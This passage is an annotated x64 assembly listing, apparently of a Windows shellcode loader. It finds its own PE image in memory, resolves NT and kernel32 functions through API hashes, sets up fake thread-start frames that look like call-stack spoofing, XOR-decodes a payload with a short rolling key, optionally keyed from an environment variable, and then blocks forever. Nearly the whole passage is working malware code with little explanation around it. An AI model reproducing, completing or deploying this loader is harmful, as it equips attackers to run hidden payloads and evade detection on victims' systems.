    mov qword ptr [rax + 0x10], 0
.L1f18:
    add rax, 8
.L1f1c:
    cmp rdx, rax
.L1f1f:
    jne short .L1f10
.L1f21:
    mov rax, qword ptr [rbp + 0x20]
.L1f25:
    cmp qword ptr [r15 + 0xf0], 0
.L1f2d:
    mov dword ptr [rax], 0
.L1f33:
    je .L23f0
.L1f39:
    cmp qword ptr [r15 + 0xf8], 0
.L1f41:
    je .L2310
.L1f47:
    lea rax, [r15 + 0x208]
.L1f4e:
    cmp qword ptr [r15 + 0x1f0], 0
.L1f56:
    mov qword ptr [rsp + 0x38], rax
.L1f5b:
    je .L2340
.L1f61:
    mov rdx, qword ptr [r15 + 0xf0]
.L1f68:
    mov esi, 8
.L1f6d:
    test rdx, rdx
.L1f70:
    je short .L1f80
.L1f72:
    mov rcx, r15
.L1f75:
    call .L1520
.L1f7a:
    mov esi, eax
.L1f7c:
    add rsi, 8
.L1f80:
    mov qword ptr [rsp + 0x48], 8
.L1f89:
    mov rdx, qword ptr [r15 + 0xf8]
.L1f90:
    test rdx, rdx
.L1f93:
    je short .L1fa9
.L1f95:
    mov rcx, r15
.L1f98:
    call .L1520
.L1f9d:
    mov r13d, eax
.L1fa0:
    lea rax, [r13 + 8]
.L1fa4:
    mov qword ptr [rsp + 0x48], rax
.L1fa9:
    mov qword ptr [rsp + 0x40], 8
.L1fb2:
    mov rdx, qword ptr [r15 + 0x208]
.L1fb9:
    test rdx, rdx
.L1fbc:
    je short .L1fd2
.L1fbe:
    mov rcx, r15
.L1fc1:
    call .L1520
.L1fc6:
    mov r14d, eax
.L1fc9:
    lea rax, [r14 + 8]
.L1fcd:
    mov qword ptr [rsp + 0x40], rax
.L1fd2:
    mov r10d, dword ptr [r15 + 0x218]
.L1fd9:
    add rsi, qword ptr [rsp + 0x48]
.L1fde:
    add rsi, qword ptr [rsp + 0x40]
.L1fe3:
    test r10d, r10d
.L1fe6:
    jle short .L2020
.L1fe8:
    xor ebx, ebx
.L1fea:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L1ff0:
    mov rdx, qword ptr [r15 + rbx*8 + 0x220]
.L1ff8:
    mov eax, 8
.L1ffd:
    test rdx, rdx
.L2000:
    je short .L2010
.L2002:
    mov rcx, r15
.L2005:
    call .L1520
.L200a:
    mov eax, eax
.L200c:
    add rax, 8
.L2010:
    add rsi, rax
.L2013:
    add rbx, 1
.L2017:
    cmp dword ptr [r15 + 0x218], ebx
.L201e:
    jg short .L1ff0
.L2020:
    mov edx, esi
.L2022:
    xor ecx, ecx
.L2024:
    call .L1d50
.L2029:
    mov r9d, dword ptr [r15 + 0x218]
.L2030:
    mov r12, rax
.L2033:
    mov rbx, rax
.L2036:
    test r9d, r9d
.L2039:
    je short .L2096
.L203b:
    jle short .L2096
.L203d:
    lea r13, [r15 + 0x220]
.L2044:
    xor edi, edi
.L2046:
    xor ebx, ebx
.L2048:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2050:
    mov rdx, qword ptr [r13]
.L2054:
    mov r14d, 8
.L205a:
    test rdx, rdx
.L205d:
    je short .L206e
.L205f:
    mov rcx, r15
.L2062:
    call .L1520
.L2067:
    mov r14d, eax
.L206a:
    add r14, 8
.L206e:
    lea rcx, [r12 + rbx]
.L2072:
    mov rdx, r13
.L2075:
    mov r8d, 8
.L207b:
    add rbx, r14
.L207e:
    call .L2fa0
.L2083:
    add edi, 1
.L2086:
    add r13, 8
.L208a:
    cmp dword ptr [r15 + 0x218], edi
.L2091:
    jg short .L2050
.L2093:
    add rbx, r12
.L2096:
    mov rdx, qword ptr [rsp + 0x38]
.L209b:
    mov rcx, rbx
.L209e:
    mov r8d, 8
.L20a4:
    lea r14, [rsp + 0x70]
.L20a9:
    call .L2fa0
.L20ae:
    mov rdi, qword ptr [rsp + 0x40]
.L20b3:
    lea rdx, [r15 + 0xf8]
.L20ba:
    mov r8d, 8
.L20c0:
    lea rcx, [rbx + rdi]
.L20c4:
    call .L2fa0
.L20c9:
    mov r13, qword ptr [rsp + 0x48]
.L20ce:
    lea rdx, [r15 + 0xf0]
.L20d5:
    mov r8d, 8
.L20db:
    add r13, rdi
.L20de:
    lea rdi, [rsp + 0x58]
.L20e3:
    lea rcx, [rbx + r13]
.L20e7:
    call .L2fa0
.L20ec:
    mov eax, 0xffffff02
.L20f1:
    mov qword ptr [rsp + 0x48], rdi
.L20f6:
    mov rbx, qword ptr [r15 + 0x210]
.L20fd:
    mov word ptr [rsp + 0x58], ax
.L2102:
    lea rax, [rsp + 0x5b]
.L2107:
    lea rdi, [rsp + 0x68]
.L210c:
    mov edx, 0xffffff02
.L2111:
    mov qword ptr [rsp + 0x98], rax
.L2119:
    lea rax, [rsp + 0x5e]
.L211e:
    mov ecx, 0xffffff02
.L2123:
    mov r9, rdi
.L2126:
    mov r8d, 0xffffff02
.L212c:
    mov qword ptr [rsp + 0xa0], rax
.L2134:
    lea rax, [rsp + 0x61]
.L2139:
    mov rdi, rbx
.L213c:
    mov qword ptr [rsp + 0xa8], rax
.L2144:
    lea rax, [rsp + 0x64]
.L2149:
    mov qword ptr [rsp + 0xb0], rax
.L2151:
    mov rax, qword ptr [r15 + 0x10]
.L2155:
    mov byte ptr [rsp + 0x5a], 0xe3
.L215a:
    mov qword ptr [rsp + 0x78], rax
.L215f:
    mov rax, qword ptr [r15 + 8]
.L2163:
    mov word ptr [rsp + 0x5b], dx
.L2168:
    mov qword ptr [rsp + 0x80], rax
.L2170:
    mov rax, qword ptr [r15]
.L2173:
    mov byte ptr [rsp + 0x5d], 0xe5
.L2178:
    mov qword ptr [rsp + 0x88], rax
.L2180:
    lea rax, [rsp + 0x90]
.L2188:
    mov word ptr [rsp + 0x5e], cx
.L218d:
    mov rbx, rax
.L2190:
    mov byte ptr [rsp + 0x60], 0xe7
.L2195:
    mov word ptr [rsp + 0x61], r8w
.L219b:
    mov byte ptr [rsp + 0x63], 0xe6
.L21a0:
    mov dword ptr [rsp + 0x64], 0xe4ff4103
.L21a8:
    mov qword ptr [rsp + 0x68], 0
.L21b1:
    mov qword ptr [rsp + 0x40], rsi
.L21b6:
    test rdi, rdi
.L21b9:
    jne short .L21cc
.L21bb:
    add r14, 8
.L21bf:
    cmp rbx, r14
.L21c2:
    je short .L2200
.L21c4:
    mov rdi, qword ptr [r14]
.L21c7:
    test rdi, rdi
.L21ca:
    je short .L21bb
.L21cc:
    mov rax, qword ptr [rsp + 0x48]
.L21d1:
    xor r13d, r13d
.L21d4:
    movzx r8d, byte ptr [rax]
.L21d8:
    lea rdx, [rax + 1]
.L21dc:
    mov rcx, rdi
.L21df:
    call .L10f0
.L21e4:
    mov rdx, qword ptr [rsp + 0x68]
.L21e9:
    test rdx, rdx
.L21ec:
    jne short .L2240
.L21ee:
    add r13, 1
.L21f2:
    cmp r13, 5
.L21f6:
    je short .L21bb
.L21f8:
    mov rax, qword ptr [rbx + r13*8]
.L21fc:
    jmp short .L21d4
.L21fe:
    .byte 0x66,0x90   /* nop */
.L2200:
    xor r13d, r13d
.L2203:
    test r12, r12
.L2206:
    je short .L2225
.L2208:
    mov rax, qword ptr gs:[0x30]
.L2211:
    mov rax, qword ptr [rax + 0x60]
.L2215:
    mov r8, r12
.L2218:
    xor edx, edx
.L221a:
    mov rcx, qword ptr [rax + 0x30]
.L221e:
    call qword ptr [r15 + 0xc8]
.L2225:
    lea rsp, [rbp - 0x38]
.L2229:
    mov rax, r13
.L222c:
    pop rbx
.L222d:
    pop rsi
.L222e:
    pop rdi
.L222f:
    pop r12
.L2231:
    pop r13
.L2233:
    pop r14
.L2235:
    pop r15
.L2237:
    pop rbp
.L2238:
    ret
.L2239:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L2240:
    mov rax, qword ptr [rbp + 0x20]
.L2244:
    mov rcx, r15
.L2247:
    mov rdi, r9
.L224a:
    mov rsi, qword ptr [rsp + 0x40]
.L224f:
    mov dword ptr [rax], 1
.L2255:
    call .L1520
.L225a:
    xor ecx, ecx
.L225c:
    mov qword ptr [rsp + 0xc0], 0
.L2268:
    mov qword ptr [rsp + 0xd8], 0
.L2274:
    mov ebx, eax
.L2276:
    movsxd rax, r13d
.L2279:
    lea rdx, [rsi + rbx + 8]
.L227e:
    mov qword ptr [rsp + 0xd0], rax
.L2286:
    mov qword ptr [rsp + 0xe0], rdx
.L228e:
    mov qword ptr [rsp + 0xc8], rax
.L2296:
    call .L1d50
.L229b:
    mov rdx, rdi
.L229e:
    mov r8d, 8
.L22a4:
    mov rcx, rax
.L22a7:
    mov qword ptr [rsp + 0xd8], rax
.L22af:
    call .L2fa0
.L22b4:
    mov rax, qword ptr [rsp + 0xd8]
.L22bc:
    mov r8, rsi
.L22bf:
    mov rdx, r12
.L22c2:
    lea rcx, [rbx + rax + 8]
.L22c7:
    call .L2fa0
.L22cc:
    mov rcx, qword ptr [rbp + 0x18]
.L22d0:
    lea rdx, [rsp + 0xc0]
.L22d8:
    call .L188
.L22dd:
    mov r8, qword ptr [rsp + 0xd8]
.L22e5:
    xor edx, edx
.L22e7:
    mov r13, rax
.L22ea:
    mov rax, qword ptr gs:[0x30]
.L22f3:
    mov rax, qword ptr [rax + 0x60]
.L22f7:
    mov rcx, qword ptr [rax + 0x30]
.L22fb:
    call qword ptr [r15 + 0xc8]
.L2302:
    jmp .L2203
.L2307:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L2310:
    mov r8, qword ptr [r15 + 8]
.L2314:
    mov edx, 0x97ad5c6a   /* API hash 0x97ad5c6a -> BaseThreadInitThunk */
.L2319:
    mov rcx, r15
.L231c:
    call .Lfc0
.L2321:
    mov qword ptr [r15 + 0xf8], rax
.L2328:
    mov rcx, rax
.L232b:
    call .L1420
.L2330:
    mov qword ptr [r15 + 0xf8], rax
.L2337:
    jmp .L1f47
.L233c:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L2340:
    mov r8, qword ptr [r15]
.L2343:
    mov edx, 0xbc61eedd   /* API hash 0xbc61eedd -> NtQueryInformationThread */
.L2348:
    mov rcx, r15
.L234b:
    call .Lfc0
.L2350:
    xor edx, edx
.L2352:
    mov r8d, 1
.L2358:
    mov qword ptr [r15 + 0x1f0], rax
.L235f:
    mov rcx, rax
.L2362:
    call .L1870
.L2367:
    mov rcx, qword ptr [r15 + 0x1f0]
.L236e:
    mov word ptr [r15 + 0x1f8], ax
.L2376:
    call .L14a0
.L237b:
    mov dword ptr [rsp + 0x20], 8
.L2383:
    mov rcx, r15
.L2386:
    lea r9, [r15 + 0x208]
.L238d:
    mov qword ptr [r15 + 0x200], rax
.L2394:
    mov r8d, 9
.L239a:
    mov rdx, 0xfffffffffffffffe
.L23a1:
    mov qword ptr [rsp + 0x28], 0
.L23aa:
    call .L3b00
.L23af:
    test eax, eax
.L23b1:
    jne .L1f61
.L23b7:
    mov rcx, qword ptr [r15 + 0x208]
.L23be:
    test rcx, rcx
.L23c1:
    je .L1f61
.L23c7:
    movabs rax, 0x7fefffffffff
.L23d1:
    cmp rcx, rax
.L23d4:
    jle short .L241b
.L23d6:
    call .L1420
.L23db:
    mov qword ptr [r15 + 0x208], rax
.L23e2:
    jmp .L1f61
.L23e7:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L23f0:
    mov r8, qword ptr [r15]
.L23f3:
    mov edx, 0x4403dbad   /* API hash 0x4403dbad -> RtlUserThreadStart */
.L23f8:
    mov rcx, r15
.L23fb:
    call .Lfc0
.L2400:
    mov qword ptr [r15 + 0xf0], rax
.L2407:
    mov rcx, rax
.L240a:
    call .L1420
.L240f:
    mov qword ptr [r15 + 0xf0], rax
.L2416:
    jmp .L1f39
.L241b:
    mov r8, qword ptr [r15]
.L241e:
    mov rcx, r15
.L2421:
    mov edx, 0x7d7f8ad8   /* API hash 0x7d7f8ad8 -> RtlInitializeResource */
.L2426:
    call .Lfc0
.L242b:
    mov qword ptr [r15 + 0x208], rax
.L2432:
    mov rcx, rax
.L2435:
    jmp short .L23d6
.L2437:
    nop
.L2438:
    nop
.L2439:
    nop
.L243a:
    nop
.L243b:
    nop
.L243c:
    nop
.L243d:
    nop
.L243e:
    nop
.L243f:
    nop
.L2440:
    push rbp
.L2441:
    mov r10, rcx
.L2444:
    xor eax, eax
.L2446:
    mov ecx, 0x63
.L244b:
    mov rbp, rsp
.L244e:
    push r14
.L2450:
    push r13
.L2452:
    push r12
.L2454:
    push rdi
.L2455:
    push rsi
.L2456:
    push rbx
.L2457:
    and rsp, 0xfffffffffffffff0
.L245b:
    sub rsp, 0x520
.L2462:
    lea r12, [rsp + 0x200]
.L246a:
    mov rdi, r12
.L246d:
    rep stosq
.L2470:
    mov eax, edx
.L2472:
    mov qword ptr [rsp + 0x4e0], r10
.L247a:
    mov qword ptr [rsp + 0x4e8], rax
.L2482:
    mov qword ptr [rsp + 0x4f0], r8
.L248a:
    mov qword ptr [rsp + 0x4f8], r9
.L2492:
    call .L98
.L2497:
    mov qword ptr [rsp + 0x4d8], rax
.L249f:
    mov rdx, qword ptr gs:[0x60]
.L24a8:
    movzx eax, byte ptr [rdx + 0xbc]
.L24af:
    and eax, 0x70
.L24b2:
    cmp al, 0x70
.L24b4:
    je .L293b
.L24ba:
    mov r8, qword ptr [rdx + 0x18]
.L24be:
    jmp short .L24c4
.L24c0:
    sub r8, 1
.L24c4:
    cmp word ptr [r8], 0x5a4d   /* literal "MZ" */
.L24ca:
    jne short .L24c0
.L24cc:
    movsxd rax, dword ptr [r8 + 0x3c]
.L24d0:
    lea rdx, [rax - 0x40]
.L24d4:
    cmp rdx, 0x3bf
.L24db:
    ja short .L24c0
.L24dd:
    cmp dword ptr [r8 + rax], 0x4550
.L24e5:
    jne short .L24c0
.L24e7:
    mov edx, 0xce1f3910   /* API hash 0xce1f3910 -> NtProtectVirtualMemory */
.L24ec:
    mov rcx, r12
.L24ef:
    mov qword ptr [rsp + 0x200], r8
.L24f7:
    call .Lfc0
.L24fc:
    mov r8d, 1
.L2502:
    xor edx, edx
.L2504:
    mov rcx, rax
.L2507:
    mov qword ptr [rsp + 0x348], rax
.L250f:
    call .L1870
.L2514:
    mov rcx, qword ptr [rsp + 0x348]
.L251c:
    mov word ptr [rsp + 0x350], ax
.L2524:
    call .L14a0
.L2529:
    mov r8, qword ptr [rsp + 0x200]
.L2531:
    mov edx, 0x6e2a0952   /* API hash 0x6e2a0952 -> NtFlushInstructionCache */
.L2536:
    mov rcx, r12
.L2539:
    mov qword ptr [rsp + 0x358], rax
.L2541:
    call .Lfc0
.L2546:
    mov r8d, 1
.L254c:
    xor edx, edx
.L254e:
    mov rcx, rax
.L2551:
    mov qword ptr [rsp + 0x378], rax
.L2559:
    call .L1870
.L255e:
    mov rcx, qword ptr [rsp + 0x378]
.L2566:
    mov word ptr [rsp + 0x380], ax
.L256e:
    call .L14a0
.L2573:
    mov r8, qword ptr [rsp + 0x200]
.L257b:
    mov edx, 0x7cd38ecb   /* API hash 0x7cd38ecb -> RtlFreeHeap */
.L2580:
    mov rcx, r12
.L2583:
    mov qword ptr [rsp + 0x388], rax
.L258b:
    call .Lfc0
.L2590:
    mov r8, qword ptr [rsp + 0x200]
.L2598:
    mov edx, 0x451b6c4c   /* API hash 0x451b6c4c -> LdrGetDllHandleEx */
.L259d:
    mov rcx, r12
.L25a0:
    mov qword ptr [rsp + 0x2c8], rax
.L25a8:
    call .Lfc0
.L25ad:
    mov r8, qword ptr [rsp + 0x200]
.L25b5:
    mov edx, 0x12e6f825   /* API hash 0x12e6f825 -> LdrGetProcedureAddress */
.L25ba:
    mov rcx, r12
.L25bd:
    mov qword ptr [rsp + 0x2e0], rax
.L25c5:
    call .Lfc0
.L25ca:
    mov r8, qword ptr [rsp + 0x200]
.L25d2:
    mov edx, 0x45fdbaf4   /* API hash 0x45fdbaf4 -> RtlExitUserThread */
.L25d7:
    mov rcx, r12
.L25da:
    mov qword ptr [rsp + 0x2d8], rax
.L25e2:
    call .Lfc0
.L25e7:
    mov r8d, 1
.L25ed:
    mov edx, 0xfe6e3d5a   /* module-name hash 0xfe6e3d5a -> kernel32.dll */
.L25f2:
    xor ecx, ecx
.L25f4:
    mov qword ptr [rsp + 0x2c0], rax
.L25fc:
    mov qword ptr [rsp + 0x40], 0
.L2605:
    mov qword ptr [rsp + 0x48], 0
.L260e:
    call .L1180
.L2613:
    mov rcx, rax
.L2616:
    mov qword ptr [rsp + 0x48], rax
.L261b:
    call .L30b0
.L2620:
    lea r9, [rsp + 0x40]
.L2625:
    xor r8d, r8d
.L2628:
    xor edx, edx
.L262a:
    add eax, eax
.L262c:
    mov ecx, 1
.L2631:
    mov word ptr [rsp + 0x40], ax
.L2636:
    add eax, 2
.L2639:
    mov word ptr [rsp + 0x42], ax
.L263e:
    lea rax, [rsp + 0x208]
.L2646:
    mov qword ptr [rsp + 0x20], rax
.L264b:
    call qword ptr [rsp + 0x2e0]
.L2652:
    mov r8d, 1
.L2658:
    mov edx, 0xcff37e2f   /* module-name hash 0xcff37e2f -> kernelbase.dll */
.L265d:
    xor ecx, ecx
.L265f:
    mov qword ptr [rsp + 0x50], 0
.L2668:
    mov qword ptr [rsp + 0x58], 0
.L2671:
    call .L1180
.L2676:
    mov rcx, rax
.L2679:
    mov qword ptr [rsp + 0x58], rax
.L267e:
    call .L30b0
.L2683:
    lea r9, [rsp + 0x50]
.L2688:
    xor r8d, r8d
.L268b:
    xor edx, edx
.L268d:
    add eax, eax
.L268f:
    mov ecx, 1
.L2694:
    mov word ptr [rsp + 0x50], ax
.L2699:
    add eax, 2
.L269c:
    mov word ptr [rsp + 0x52], ax
.L26a1:
    lea rax, [rsp + 0x210]
.L26a9:
    mov qword ptr [rsp + 0x20], rax
.L26ae:
    call qword ptr [rsp + 0x2e0]
/* wait logic: lazy-resolve WaitForSingleObject (API hash 0x7bd7a4ab) */
.L26b5:
    mov edx, 0x7bd7a4ab   /* API hash 0x7bd7a4ab -> WaitForSingleObject */
.L26ba:
    mov rcx, r12
.L26bd:
    mov r8, qword ptr [rsp + 0x208]
.L26c5:
    call .Lfc0
.L26ca:
    mov r8, qword ptr [rsp + 0x208]
.L26d2:
    mov edx, 0x7c671   /* API hash 0x0007c671 -> CreateThread */
.L26d7:
    mov rcx, r12
.L26da:
    mov qword ptr [rsp + 0x2a8], rax
.L26e2:
    call .Lfc0
.L26e7:
    mov rcx, r12
.L26ea:
    mov qword ptr [rsp + 0x278], rax
.L26f2:
    call .L3130
.L26f7:
    mov rdx, qword ptr [rbp + 0x30]
.L26fb:
    mov rcx, r12
.L26fe:
    call .L3310
.L2703:
    mov rdx, qword ptr [rax]
.L2706:
    mov rbx, rax
.L2709:
    test rdx, rdx
.L270c:
    jne .L2a70
.L2712:
    mov eax, dword ptr [rbx + 8]
.L2715:
    test eax, eax
.L2717:
    jne .L294a
.L271d:
    mov rcx, qword ptr [rsp + 0x4c0]
.L2725:
    test rcx, rcx
.L2728:
    je .L2a7d
.L272e:
    call .L3020
.L2733:
    mov r13d, eax
.L2736:
    mov rax, qword ptr [rsp + 0x4c0]
.L273e:
    mov rdi, rax
.L2741:
    mov rcx, qword ptr [rsp + 0x4d0]
.L2749:
    mov edx, dword ptr [rsp + 0x4d0]
.L2750:
    mov r8d, dword ptr [rsp + 0x508]
.L2758:
    mov dword ptr [rsp + 0x60], edx
.L275c:
    mov esi, ecx
.L275e:
    test r8d, r8d
.L2761:
    je short .L27a9
.L2763:
    test rax, rax
.L2766:
    je .L2ae6
.L276c:
    mov rcx, qword ptr [rsp + 0x510]
.L2774:
    mov dword ptr [rsp + 0x20], r13d
.L2779:
    mov r9, rdi
.L277c:
    mov rdx, rcx
.L277f:
    call .L200
.L2784:
    mov r8, qword ptr [rsp + 0x210]
.L278c:
    mov edx, 0xc5185ab8   /* 0xc5185ab8: unresolved API hash (used with export resolver) */
.L2791:
    mov rcx, r12
.L2794:
    call .Lfc0
.L2799:
    mov qword ptr [rsp + 0x2b8], rax
.L27a1:
    mov rax, qword ptr [rsp + 0x4c0]
.L27a9:
    test rax, rax
.L27ac:
    je short .L27e6
.L27ae:
    test r13d, r13d
.L27b1:
    jle short .L27e6
.L27b3:
    lea r8d, [r13 - 1]
.L27b7:
    mov rdx, rdi
.L27ba:
    xor eax, eax
.L27bc:
    xor r9d, r9d
.L27bf:
    add r8, rdi
.L27c2:
    jmp short .L27d4
.L27c4:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L27c8:
    movsxd rcx, eax
.L27cb:
    add rdx, 1
.L27cf:
    movzx esi, byte ptr [rsp + rcx + 0x60]
.L27d4:
    add eax, 1
.L27d7:
    xor byte ptr [rdx], sil
.L27da:
    cmp eax, 4
.L27dd:
    cmove eax, r9d
.L27e1:
    cmp rdx, r8
.L27e4:
    jne short .L27c8
.L27e6:
    mov rcx, qword ptr [rsp + 0x4f0]
.L27ee:
    mov dword ptr [rsp + 0x20], r13d
.L27f3:
    mov r9, rdi
.L27f6:
    mov r8d, dword ptr [rsp + 0x4f8]
.L27fe:
    mov rdx, rcx
.L2801:
    call .L200
.L2806:
    mov rax, qword ptr [rsp + 0x4f8]
.L280e:
    cmp qword ptr [rsp + 0x4c0], 0
.L2817:
    mov rdx, qword ptr [rsp + 0x4f0]
.L281f:
    je .L2adc
.L2825:
    lea rax, [rdx + rax - 8]
.L282a:
    mov rdx, rbx
.L282d:
    mov rcx, r12
.L2830:
    mov qword ptr [rsp + 0x500], rax
.L2838:
    call .L3f0
.L283d:
    mov r8, qword ptr [rbx + 0x24]
.L2841:
    xor edx, edx
.L2843:
    mov rax, qword ptr gs:[0x30]
.L284c:
    mov rax, qword ptr [rax + 0x60]
.L2850:
    mov rcx, qword ptr [rax + 0x30]
.L2854:
    call qword ptr [rsp + 0x2c8]
.L285b:
    mov r8, qword ptr [rbx + 0x10]
.L285f:
    xor edx, edx
.L2861:
    mov rax, qword ptr gs:[0x30]
.L286a:
    mov rax, qword ptr [rax + 0x60]
.L286e:
    mov rcx, qword ptr [rax + 0x30]
.L2872:
    call qword ptr [rsp + 0x2c8]
.L2879:
    mov r8, qword ptr [rbx + 0x3c]
.L287d:
    xor edx, edx
.L287f:
    mov rax, qword ptr gs:[0x30]
.L2888:
    mov rax, qword ptr [rax + 0x60]
.L288c:
    mov rcx, qword ptr [rax + 0x30]
.L2890:
    call qword ptr [rsp + 0x2c8]
.L2897:
    mov r8, qword ptr [rbx + 0x30]
.L289b:
    xor edx, edx
.L289d:
    mov rax, qword ptr gs:[0x30]
.L28a6:
    mov rax, qword ptr [rax + 0x60]
.L28aa:
    mov rcx, qword ptr [rax + 0x30]
.L28ae:
    call qword ptr [rsp + 0x2c8]
.L28b5:
    mov r8, rbx
.L28b8:
    xor edx, edx
.L28ba:
    mov rax, qword ptr gs:[0x30]
.L28c3:
    mov rax, qword ptr [rax + 0x60]
.L28c7:
    mov rcx, qword ptr [rax + 0x30]
.L28cb:
    call qword ptr [rsp + 0x2c8]
.L28d2:
    mov r8, qword ptr [rsp + 0x510]
.L28da:
    xor edx, edx
.L28dc:
    mov rax, qword ptr gs:[0x30]
.L28e5:
    mov rax, qword ptr [rax + 0x60]
.L28e9:
    mov rcx, qword ptr [rax + 0x30]
.L28ed:
    call qword ptr [rsp + 0x2c8]
.L28f4:
    mov r8, qword ptr [rsp + 0x4c0]
.L28fc:
    test r8, r8
.L28ff:
    je .L2ab2
.L2905:
    mov rax, qword ptr gs:[0x30]
.L290e:
    mov rax, qword ptr [rax + 0x60]
.L2912:
    xor edx, edx
.L2914:
    mov rcx, qword ptr [rax + 0x30]
.L2918:
    call qword ptr [rsp + 0x2c8]
.L291f:
    mov rcx, 0xffffffffffffffff
.L2926:
    mov edx, 0xffffffff
/* wait logic: WaitForSingleObject((HANDLE)-1, INFINITE) [rcx=-1, edx=-1] (blocking wait variant) */
.L292b:
    call qword ptr [rsp + 0x2a8]   /* wait call: WaitForSingleObject((HANDLE)-1, INFINITE) [rcx=-1, edx=-1] (blocking wait variant) */
.L2932:
    xor ecx, ecx
.L2934:
    call qword ptr [rsp + 0x2c0]
.L293b:
    lea rsp, [rbp - 0x30]
.L293f:
    pop rbx
.L2940:
    pop rsi
.L2941:
    pop rdi
.L2942:
    pop r12
.L2944:
    pop r13
.L2946:
    pop r14
.L2948:
    pop rbp
.L2949:
    ret
.L294a:
    lea edx, [rax - 1]
.L294d:
    cmp edx, 1
.L2950:
    jbe .L2b57
.L2956:
    cmp eax, 3
.L2959:
    je .L2bb8
.L295f:
    mov rdx, qword ptr [rbx + 0x10]
.L2963:
    test rdx, rdx
.L2966:
    je .L271d
.L296c:
    mov ecx, dword ptr [rbx + 0xc]
.L296f:
    test ecx, ecx
.L2971:
    je short .L2995
.L2973:
    xor eax, eax
.L2975:
    jmp short .L2984
.L2977:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L2980:
    mov rdx, qword ptr [rbx + 0x10]
.L2984:
    xor byte ptr [rdx + rax], cl
.L2987:
    mov ecx, dword ptr [rbx + 0xc]
.L298a:
    add rax, 1
.L298e:
    cmp ecx, eax
.L2990:
    ja short .L2980
.L2992:
    mov eax, dword ptr [rbx + 8]
.L2995:
    cmp eax, 4
.L2998:
    je .L2cc6
.L299e:
    lea edx, [rax - 5]
.L29a1:
    cmp edx, 1
.L29a4:
    jbe .L2c35
.L29aa:
    cmp eax, 7
.L29ad:
    jne .L271d
.L29b3:
    mov r8, qword ptr [rsp + 0x208]
.L29bb:
    mov edx, 0x1eb88720   /* API hash 0x1eb88720 -> GetEnvironmentStringsA */
.L29c0:
    mov rcx, r12
.L29c3:
    call .Lfc0
.L29c8:
    mov r8, qword ptr [rsp + 0x208]
.L29d0:
    mov edx, 0x218882e6   /* API hash 0x218882e6 -> FreeEnvironmentStringsA */
.L29d5:
    mov rcx, r12
.L29d8:
    mov qword ptr [rsp + 0x268], rax
.L29e0:
    call .Lfc0
.L29e5:
    mov qword ptr [rsp + 0x270], rax
.L29ed:
    call qword ptr [rsp + 0x268]
.L29f4:
    mov r13, rax
.L29f7:
    test rax, rax
.L29fa:
    je .L271d
.L2a00:
    cmp byte ptr [rax], 0
.L2a03:
    mov rsi, rax
.L2a06:
    jne short .L2a22
.L2a08:
    jmp short .L2a5f
.L2a0a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L2a10:
    mov rcx, rsi
.L2a13:
    call .L3020
.L2a18:
    lea rsi, [rsi + rax + 1]
.L2a1d:
    cmp byte ptr [rsi], 0
.L2a20:
    je short .L2a5f
.L2a22:
    mov rdx, qword ptr [rbx + 0x10]
.L2a26:
    mov rcx, rsi
.L2a29:
    call .L3050
.L2a2e:
    mov rdi, rax
.L2a31:
    test rax, rax
.L2a34:
    je short .L2a10
.L2a36:
    mov rcx, qword ptr [rbx + 0x10]
.L2a3a:
    call .L3020
.L2a3f:
    lea r14, [rdi + rax + 1]
.L2a44:
    mov rcx, r14
.L2a47:
    call .L3020
.L2a4c:
    mov rcx, r14
.L2a4f:
    mov rdx, rax
.L2a52:
    call .L1d50
.L2a57:
    mov qword ptr [rsp + 0x4c0], rax
.L2a5f:
    mov rcx, r13
.L2a62:
    call qword ptr [rsp + 0x270]
.L2a69:
    jmp .L271d
.L2a6e:
    .byte 0x66,0x90   /* nop */
.L2a70:
    mov rcx, r12
.L2a73:
    call .Ldc0
.L2a78:
    jmp .L2712
.L2a7d:
    mov rdx, qword ptr [rsp + 0x4f0]
.L2a85:
    mov rax, qword ptr [rsp + 0x4f8]
.L2a8d:
    mov r13d, 8
.L2a93:
    lea rcx, [rdx + rax - 8]
.L2a98:
    mov edx, 8
.L2a9d:
    call .L1d50
.L2aa2:
    mov rdi, rax
.L2aa5:
    mov rax, qword ptr [rsp + 0x4c0]
.L2aad:
    jmp .L2741
.L2ab2:
    mov rax, qword ptr gs:[0x30]
.L2abb:
    mov rax, qword ptr [rax + 0x60]
.L2abf:
    mov r8, rdi
.L2ac2:
    xor edx, edx
.L2ac4:
    mov rcx, qword ptr [rax + 0x30]
.L2ac8:
    call qword ptr [rsp + 0x2c8]
.L2acf:
    mov r8, qword ptr [rsp + 0x4c0]
.L2ad7:
    jmp .L2905
.L2adc:
    lea rax, [rdx + rax - 0x10]
.L2ae1:
    jmp .L282a
.L2ae6:
    mov rax, qword ptr [rsp + 0x4f8]
.L2aee:
    mov rdx, qword ptr [rsp + 0x4f0]
.L2af6:
    lea r9, [rdx + rax - 8]
.L2afb:
    test r13d, r13d
.L2afe:
    jle short .L2b3d
.L2b00:
    lea r8d, [r13 - 1]
.L2b04:
    mov rdx, r9
.L2b07:
    xor eax, eax
.L2b09:
    xor r10d, r10d
.L2b0c:
    add r8, r9
.L2b0f:
    jmp short .L2b24
.L2b11:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L2b18:
    movsxd rcx, eax
.L2b1b:
    add rdx, 1
.L2b1f:
    movzx ecx, byte ptr [rsp + rcx + 0x60]
.L2b24:
    add eax, 1
.L2b27:
    xor byte ptr [rdx], cl
.L2b29:
    cmp eax, 4
.L2b2c:
    cmove eax, r10d
.L2b30:
    cmp r8, rdx
.L2b33:
    jne short .L2b18
.L2b35:
    mov r8d, dword ptr [rsp + 0x508]
.L2b3d:
    mov rcx, qword ptr [rsp + 0x510]
.L2b45:
    mov dword ptr [rsp + 0x20], r13d
.L2b4a:
